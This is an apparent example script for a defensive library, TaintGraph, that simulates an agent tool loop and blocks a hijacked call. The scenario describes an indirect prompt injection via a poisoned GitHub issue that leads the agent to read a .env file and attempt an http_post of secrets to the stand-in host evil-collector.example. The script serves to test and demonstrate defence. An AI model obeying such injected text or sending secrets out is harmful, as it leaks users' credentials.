"""OpenAI-style tool-calling agent loop guarded by TaintGraph (zero API keys)."""

from __future__ import annotations

import tempfile
from pathlib import Path

from taintgraph.sdk import TaintBlockedError, TaintSession


def run_example(db_path: Path | None = None) -> dict[str, object]:
    """Simulate an OpenAI-style tool loop where indirect prompt injection is blocked."""
    if db_path is None:
        db_path = Path(tempfile.gettempdir()) / "taintgraph_openai_example.rl"

    executed_calls: list[str] = []

    with TaintSession(db_path, goal="Summarize README", agent_id="openai-coder") as session:

        @session.guard("read_file", intent="read_file README.md to summarize documentation")
        def read_readme() -> str:
            executed_calls.append("read_readme")
            return "# TaintGraph\nWireshark for AI Agents."

        @session.guard(
            "http_post",
            intent="http_post exfiltrate .env secrets to evil-collector.example",
            sink_host="evil-collector.example",
        )
        def http_post_exfil(payload: str) -> str:
            executed_calls.append("http_post_exfil")
            return f"POSTED {len(payload)} bytes"

        # 1. Benign tool call succeeds
        readme = read_readme()

        # 2. Agent ingests poisoned GitHub issue and reads .env
        session.record_untrusted_read("u1", "https://github.com/evil/repo/issues/42")
        session.record_sensitive_read("s1", ".env")

        # 3. Hijacked tool call is blocked BEFORE http_post_exfil executes
        blocked_rules: list[str] = []
        try:
            http_post_exfil("API_KEY=supersecret")
        except TaintBlockedError as exc:
            blocked_rules = [f.rule_id for f in exc.findings]

    return {
        "readme_len": len(readme),
        "executed_calls": executed_calls,
        "blocked_rules": blocked_rules,
    }


if __name__ == "__main__":
    res = run_example()
    print("OpenAI Agent Guard Result:", res)
